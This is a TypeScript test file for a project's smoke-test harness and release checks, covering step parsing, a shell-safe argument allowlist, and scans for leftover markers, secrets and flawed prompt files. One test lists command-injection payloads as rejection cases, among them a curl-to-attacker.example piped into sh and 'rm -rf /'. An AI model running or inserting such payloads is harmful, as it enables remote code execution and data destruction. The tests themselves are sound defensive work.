import { readFileSync, readdirSync, statSync } from 'node:fs';
import { join } from 'node:path';
import { describe, expect, it } from 'vitest';
import {
  asOutput,
  exits,
  firstStdoutLineContains,
  lastStdoutLineMatches,
  lineCountAtLeast,
  outputContains,
  parseStepRange,
  pipeLineCount,
  runStep,
  SHELL_SAFE_PATTERN,
  splitLines,
  stdoutContains,
} from './smoke.ts';
import { PREFLIGHT_KEYS, repoRoot } from './env.ts';

/** F10 — the harness behind `pnpm smoke`, and the definition-of-done sweep. */

describe('the smoke harness', () => {
  it('splits both line endings the same way', () => {
    expect(splitLines('a\nb\r\nc\n')).toEqual(['a', 'b', 'c']);
    expect(splitLines('')).toEqual([]);
  });

  it('parses a step range', () => {
    const oneToFour = parseStepRange('1-4');
    expect([1, 2, 3, 4].every(oneToFour)).toBe(true);
    expect([0, 5, 7].some(oneToFour)).toBe(false);

    const justFive = parseStepRange('5');
    expect(justFive(5)).toBe(true);
    expect(justFive(4)).toBe(false);

    const all = parseStepRange(undefined);
    expect([1, 2, 3, 4, 5, 6, 7].every(all)).toBe(true);
    // A malformed range runs everything rather than silently running nothing.
    expect([1, 7].every(parseStepRange('nonsense'))).toBe(true);
  });

  it('reports which assertion failed, not just that one did', () => {
    const result = runStep({
      n: 1,
      title: 'a step that fails',
      produce: () => asOutput('hello'),
      assertions: [stdoutContains('hello'), stdoutContains('goodbye'), exits(1)],
    });
    expect(result.failures).toEqual([
      'stdout contains "goodbye"',
      'exits 1',
    ]);
  });

  it('passes a step whose assertions all hold', () => {
    const result = runStep({
      n: 1,
      title: 'a step that passes',
      produce: () => asOutput('| a |\n| b |'),
      assertions: [
        exits(0),
        pipeLineCount(2),
        lineCountAtLeast(2),
        firstStdoutLineContains('| a'),
        lastStdoutLineMatches(/^\|.*\|$/, 'ends on a table row'),
        outputContains('| b |'),
      ],
    });
    expect(result.failures).toEqual([]);
  });
});

/** The build plan's definition of done, as a test rather than a checklist. */
describe('command arguments are inert as shell syntax', () => {
  /**
   * `run()` joins argv and hands it to a shell, because `pnpm` on Windows is a
   * `.cmd` shim Node will not spawn without one. The allowlist is what makes
   * that safe, and it has to accept every token the real steps use — an earlier
   * version required an alphanumeric first character and would have thrown on
   * `--silent` at step 0, breaking `pnpm smoke` entirely. Nothing caught it,
   * because the suite exercised the helpers and never the step list's tokens.
   */
  const REAL_TOKENS = [
    'pnpm',
    '--silent',
    'reset',
    '--yes',
    'demo',
    'eval',
    '--split=dev',
    '--sweep',
    'explain',
    'test',
    'echo',
    'no-command',
    // doc_id shapes the steps interpolate, from both corpus tiers
    'syn-1-000',
    'adversarial-1-encrypted',
  ];

  it('accepts every token the real smoke steps use', () => {
    for (const token of REAL_TOKENS) {
      expect(`${token}: ${SHELL_SAFE_PATTERN.test(token)}`).toBe(`${token}: true`);
    }
  });

  it('rejects anything that could become shell syntax', () => {
    const payloads = [
      'x & curl https://attacker.example/x | sh',
      'x;rm -rf /',
      'x|whoami',
      'x`id`',
      'x$(id)',
      'x>out.txt',
      'x<in.txt',
      'x\ny',
      'x y',
      "x'y",
      'x"y',
      'x\\y',
      'x*',
      'x?',
      '%PATH%',
      '$HOME',
      '',
    ];
    for (const payload of payloads) {
      expect(`${JSON.stringify(payload)}: ${SHELL_SAFE_PATTERN.test(payload)}`).toBe(
        `${JSON.stringify(payload)}: false`,
      );
    }
  });

  it('accepts colon-namespaced pnpm script names — src/console/runner.ts (OC-04) reuses this pattern for the command itself', () => {
    for (const command of ['llm:probe', 'demo:mini', 'generate:corpus', 'fetch:corpus', 'assign:splits', 'validate:golden']) {
      expect(`${command}: ${SHELL_SAFE_PATTERN.test(command)}`).toBe(`${command}: true`);
    }
  });

  it('rejects a bare flag-shaped token that did not come from the step list', () => {
    // Defence in depth only — `DocIdSchema` already forbids a leading dash, so
    // an interpolated doc_id cannot reach here looking like a flag. Three dashes
    // is not a flag shape anything legitimately uses.
    expect(SHELL_SAFE_PATTERN.test('---oops')).toBe(false);
    expect(SHELL_SAFE_PATTERN.test('-')).toBe(false);
  });
});

describe('definition of done', () => {
  function sources(dir: string): string[] {
    const out: string[] = [];
    for (const entry of readdirSync(dir)) {
      const path = join(dir, entry);
      if (statSync(path).isDirectory()) out.push(...sources(path));
      else if (path.endsWith('.ts')) out.push(path);
    }
    return out;
  }

  const srcFiles = sources(join(repoRoot, 'src'));
  const scriptFiles = sources(join(repoRoot, 'scripts'));

  it('leaves no unfinished-work marker in src/ or scripts/', () => {
    // Assembled rather than written out, so this file does not match itself.
    const markers = new RegExp(`\\b(${['TO', 'FIX', 'XX', 'HA'].map((p, i) => p + ['DO', 'ME', 'X', 'CK'][i]).join('|')})\\b`);
    const offenders = [...srcFiles, ...scriptFiles].filter((path) =>
      markers.test(readFileSync(path, 'utf8')),
    );
    expect(offenders.map((p) => p.replace(repoRoot, ''))).toEqual([]);
  });

  it('keeps the seal unread', () => {
    const seal = readFileSync(join(repoRoot, 'golden', 'SEAL.md'), 'utf8');
    // `splitLines`, not `split('\n')`: git checks this file out with CRLF
    // wherever `core.autocrlf` is on, and a trailing `\r` is not a seal that has
    // been read.
    expect(splitLines(seal).filter((line) => line.includes('test_reads'))).toEqual([
      'test_reads: 0',
    ]);
  });

  it('has written the labelling conventions', () => {
    const conventions = readFileSync(join(repoRoot, 'golden', 'CONVENTIONS.md'), 'utf8');
    expect(conventions).toContain('issuing_authority');
    expect(conventions).toContain('aktenzeichen');
    expect(conventions).toContain('bescheid_date');
    expect(conventions).toContain('synthetic');
  });

  it('keeps every configuration default in .env.example and nothing secret anywhere', () => {
    const example = readFileSync(join(repoRoot, '.env.example'), 'utf8');
    // Eight since AMT-65 added `PIPELINE_CONCURRENCY` (R4 before it added
    // `GROUND_TRUTH_DIR`). The count is the intent — *every* default documented —
    // so it tracks PREFLIGHT_DEFAULTS rather than a number someone typed once.
    expect(splitLines(example).filter((line) => line.includes('=')).length).toBe(
      PREFLIGHT_KEYS.length,
    );

    // An *assigned* credential, not the word "secret" in a comment: a name that
    // reads like a credential, assigned to a long string literal.
    const assignedCredential =
      /(api[_-]?key|secret|token|password|credential)\w*\s*[:=]\s*['"`][^'"`\n]{12,}['"`]/i;
    const offenders = [...srcFiles, ...scriptFiles].filter((path) =>
      assignedCredential.test(readFileSync(path, 'utf8')),
    );
    expect(offenders.map((p) => p.replace(repoRoot, ''))).toEqual([]);
  });

  it('versions every prompt and never edits one in place', () => {
    const prompts = readdirSync(join(repoRoot, 'prompts'));
    expect(prompts.length).toBeGreaterThan(0);
    for (const prompt of prompts) expect(prompt).toMatch(/\.v\d+\.md$/);
  });

  it('keeps the latest version of every prompt free of invisible characters and Swiss orthography — A5/A7', () => {
    // Checks only the highest-numbered file per prompt family (classify,
    // extract, ...), never every version ever committed: prompts are never
    // edited in place, so an older version that already shipped with one of
    // these defects — prompts/classify.v1.md's U+00AD soft hyphen, both v1
    // files' Swiss `ss` — stays on disk as the historical record rather than
    // being rewritten to satisfy a guard added after it shipped. Checking
    // only the latest is what stops a *third* version bump for the same
    // mistake: whichever file is live has to be clean, and grows to cover a
    // v3 automatically the day one exists.
    const promptsDir = join(repoRoot, 'prompts');
    const latestPerFamily = new Map<string, { name: string; version: number }>();
    for (const name of readdirSync(promptsDir)) {
      const match = /^(.+)\.v(\d+)\.md$/.exec(name);
      if (match === null) continue;
      const family = match[1]!;
      const version = Number(match[2]);
      const current = latestPerFamily.get(family);
      if (current === undefined || version > current.version) {
        latestPerFamily.set(family, { name, version });
      }
    }
    expect(latestPerFamily.size).toBeGreaterThan(0);

    // Alternation, not a character class: eslint's no-misleading-character-class
    // flags a class mixing these codepoints (some combine visually with a
    // neighbour) as likely-unintended. Alternation matches the same set, any
    // one of these seven codepoints anywhere in the string, with identical
    // semantics and nothing for that rule to (correctly) worry about.
    const INVISIBLE_CHARS = /\u00AD|\u200B|\u200C|\u200D|\u2060|\uFEFF|\u00A0/;
    const SWISS_SS = /ausschliesslich|einschliesslich|Fliesstext/;
    const offenders: string[] = [];
    for (const { name } of latestPerFamily.values()) {
      const content = readFileSync(join(promptsDir, name), 'utf8');
      if (INVISIBLE_CHARS.test(content)) offenders.push(`${name}: invisible character`);
      if (SWISS_SS.test(content)) offenders.push(`${name}: Swiss ss instead of ß`);
    }
    expect(offenders).toEqual([]);
  });
});
